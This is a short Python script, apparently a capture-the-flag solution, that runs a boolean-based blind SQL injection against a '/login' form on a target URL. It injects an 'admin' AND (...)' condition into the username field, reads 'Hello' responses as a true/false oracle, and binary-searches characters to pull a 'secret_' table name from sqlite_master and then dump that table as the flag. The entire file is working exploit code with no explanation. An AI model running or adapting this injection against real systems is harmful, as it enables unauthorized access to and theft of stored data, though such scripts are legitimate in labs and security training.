import sys, urllib.request, urllib.parse
BASE = sys.argv[1].rstrip("/")
def oracle(cond):
    u = "admin' AND (" + cond + ") -- "
    d = urllib.parse.urlencode({"username": u, "password": "x"}).encode()
    r = urllib.request.urlopen(BASE + "/login", d).read().decode()
    if r.startswith("SQL error"): raise SystemExit(r)
    return r.startswith("Hello")
def extract(expr):
    out = ""
    i = 1
    while True:
        if not oracle(f"length(({expr}))>={i}"): return out
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(f"unicode(substr(({expr}),{i},1))>{mid}"): lo = mid + 1
            else: hi = mid
        out += chr(lo); i += 1
tbl = extract("select name from sqlite_master where type='table' and name like 'secret\\_%' escape '\\'")
print("table", tbl, file=sys.stderr)
print("FLAG", extract(f"select * from {tbl}"), file=sys.stderr)
